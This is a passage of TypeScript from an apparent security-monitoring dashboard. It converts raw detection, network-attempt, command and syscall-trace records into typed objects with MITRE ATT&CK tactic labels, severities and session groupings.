          commands: asOptionalNumber(row.commands),
          duration_ms: asOptionalNumber(row.duration_ms),
        });
      }
    }
  }

  const detections: DetectionRecord[] = rawDetections
    .filter((d): d is Record<string, unknown> => Boolean(d && typeof d === "object"))
    .map(row => {
      const evs = Array.isArray(row.resolved_evidence) ? row.resolved_evidence : [];
      const tier = asString(row.confidence_tier, "moderate");
      return {
        schema_version: asNumber(row.schema_version, 1),
        ts: asString(row.ts),
        detection_id: asString(row.detection_id),
        rule_id: asString(row.rule_id),
        rule_version: asString(row.rule_version, "1.0.0"),
        mitre_data_version: asString(row.mitre_data_version, "ATT&CK-Enterprise-Linux-v15.1"),
        title: asString(row.title),
        severity: asSeverity(row.severity) ?? "medium",
        confidence: asNumber(row.confidence, 0.5),
        confidence_tier: tier === "high" || tier === "tentative" ? tier : "moderate",
        confidence_rationale: asString(row.confidence_rationale),
        supporting_event_ids: Array.isArray(row.supporting_event_ids)
          ? row.supporting_event_ids.filter((x): x is string => typeof x === "string")
          : [],
        evidence: evs
          .filter((e): e is Record<string, unknown> => Boolean(e && typeof e === "object"))
          .map(e => ({
            kind: typeof e.kind === "string" ? e.kind : undefined,
            event_id: asString(e.event_id),
            session_id: typeof e.session_id === "string" ? e.session_id : undefined,
            command_id: typeof e.command_id === "string" ? e.command_id : undefined,
            ts: typeof e.ts === "string" ? e.ts : undefined,
            detail: asString(e.detail),
          })),
        tactic_ids: Array.isArray(row.tactic_ids) ? row.tactic_ids.filter((x): x is string => typeof x === "string") : [],
        technique_ids: Array.isArray(row.technique_ids)
          ? row.technique_ids.filter((x): x is string => typeof x === "string")
          : [],
        attribution_specificity: row.attribution_specificity === "tactic_only" ? "tactic_only" : "exact_technique",
        session_id: typeof row.session_id === "string" ? row.session_id : undefined,
        campaign_key: asString(row.campaign_key),
        src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
      };
    });

  const networkAttempts: NetworkAttemptRecord[] = rawNetworks
    .filter((n): n is Record<string, unknown> => Boolean(n && typeof n === "object"))
    .map(row => {
      const outcome = asString(row.outcome, "unconfirmed");
      return {
        schema_version: asNumber(row.schema_version, 1),
        ts: asString(row.ts),
        source: row.source === "host_firewall" ? "host_firewall" : "syscall_trace",
        session_id: typeof row.session_id === "string" ? row.session_id : undefined,
        command_id: typeof row.command_id === "string" ? row.command_id : undefined,
        pid: asOptionalNumber(row.pid),
        process: typeof row.process === "string" ? row.process : undefined,
        exe: typeof row.exe === "string" ? row.exe : undefined,
        syscall: asString(row.syscall),
        family: asString(row.family),
        protocol: asString(row.protocol),
        dst_host: typeof row.dst_host === "string" ? row.dst_host : undefined,
        dst_ip: asString(row.dst_ip),
        dst_port: asOptionalNumber(row.dst_port),
        dns_query: typeof row.dns_query === "string" ? row.dns_query : undefined,
        dns_qtype: typeof row.dns_qtype === "string" ? row.dns_qtype : undefined,
        outcome:
          outcome === "denied" || outcome === "timed_out" || outcome === "policy_allowed"
            ? outcome
            : "unconfirmed",
        result: asString(row.result),
        raw: typeof row.raw === "string" ? row.raw : undefined,
      };
    });

  const detById = new Map(detections.map(d => [d.detection_id, d]));

  let totalTraceLines = 0;
  const events: CommandTelemetry[] = rawCommands
    .filter((c): c is Record<string, unknown> => Boolean(c && typeof c === "object"))
    .map(c => {
      const cid = asString(c.command_id);
      const sid = asString(c.session_id, "unknown");
      const cmd = asString(c.normalized_command);
      const raw = c.was_decoded && typeof c.typed_command === "string" ? c.typed_command : undefined;
      const hint = c.ml_hint && typeof c.ml_hint === "object" ? (c.ml_hint as Record<string, unknown>) : undefined;
      const relDets = Array.isArray(c.related_detection_ids)
        ? c.related_detection_ids.filter((id): id is string => typeof id === "string").map(id => detById.get(id)).filter((d): d is DetectionRecord => Boolean(d))
        : [];
      const topDet = [...relDets].sort((a, b) => compareSeverity(a.severity, b.severity))[0];
      const tacticId = hint
        ? asString(hint.predicted_tactic_id, topDet?.tactic_ids[0] ?? "TA0007")
        : (topDet?.tactic_ids[0] ?? "TA0007");
      const predictedName = hint
        ? tacticName(tacticId, typeof hint.predicted_tactic_name === "string" ? hint.predicted_tactic_name : null)
        : tacticName(tacticId);
      const confidence = hint ? asNumber(hint.confidence, topDet?.confidence ?? 0.5) : (topDet?.confidence ?? 0.5);
      const severity = topDet?.severity ?? inferSeverity(tacticId, confidence, cmd, Boolean(raw));

      const traceEntries = opts?.tracesByCommandId?.[cid] ?? [];
      const syscalls: SyscallLine[] = [];
      for (const entry of traceEntries) {
        if (typeof entry.text !== "string") continue;
        totalTraceLines += 1;
        const parsed = parseStraceLine(entry.text, entry.line_number);
        if (parsed) syscalls.push(parsed);
      }

      const sMeta = sessionInfo.get(sid);
      return {
        id: cid || `${sid}-${c.ts}`,
        command_id: cid || undefined,
        session_id: sid,
        command_ts: asString(c.ts),
        end_ts: typeof c.end_ts === "string" ? c.end_ts : undefined,
        duration_ms: asOptionalNumber(c.duration_ms),
        analyzed_at: asString(c.end_ts, asString(c.ts)),
        src_ip: asString(c.src_ip, "local"),
        src_port: sMeta?.srcPort,
        user: sMeta?.user ?? "deploy",
        mode: "interactive" as SessionMode,
        cwd: asString(c.cwd, "/home/deploy"),
        cmd,
        raw,
        encoding: detectEncoding(raw),
        exit_code: typeof c.exit_code === "number" ? c.exit_code : null,
        trace_status: asTraceStatus(c.trace_status),
        trace_bytes: asOptionalNumber(c.trace_bytes),
        trace_truncated: typeof c.trace_truncated === "boolean" ? c.trace_truncated : undefined,
        trace_ref: typeof c.trace_ref === "string" ? c.trace_ref : undefined,
        previous_tactic: null,
        predicted_tactic_id: tacticId,
        predicted_tactic_name: predictedName,
        confidence,
        severity,
        likely_next_tactics: [],
        possible_techniques: topDet
          ? topDet.technique_ids.map(tid => ({ technique_id: tid, name: topDet.title, description: topDet.confidence_rationale }))
          : [],
        session_progression: [tacticId],
        all_tactic_probabilities: { [tacticId]: confidence },
        syscalls,
        raw_jsonl: JSON.stringify(c, null, 2),
      };
    })
    .sort((a, b) => b.command_ts.localeCompare(a.command_ts));

  const activeIds = new Set<string>();
  for (const s of rawSessions) {
    if (!s || typeof s !== "object") continue;
    const rec = s as Record<string, unknown>;
    const sid = asString(rec.session_id);
    if (sid && !rec.ended_at) activeIds.add(sid);
  }

  const label = asString(snap.dataset_label, "analyst-api");
  return {
    source: opts?.source ?? "analyst-api",
    sourceLabel: opts?.sourceLabel ?? `BlackSpider Analyst API (${label})`,
    loadedAt: asString(snap.generated_at, new Date().toISOString()),
    hostLabel: "web-prod-01",
    events,
    sessions: buildSessions(events, activeIds, detections, networkAttempts),
    authEvents,
    networkAttempts,
    detections,
    rawSyscallsCount: totalTraceLines,
    notes: [
      `Loaded schema v${asNumber(snap.schema_version, 1)} snapshot (${detections.length} detections, ${events.length} commands, ${networkAttempts.length} network attempts).`,
    ],
  };
}
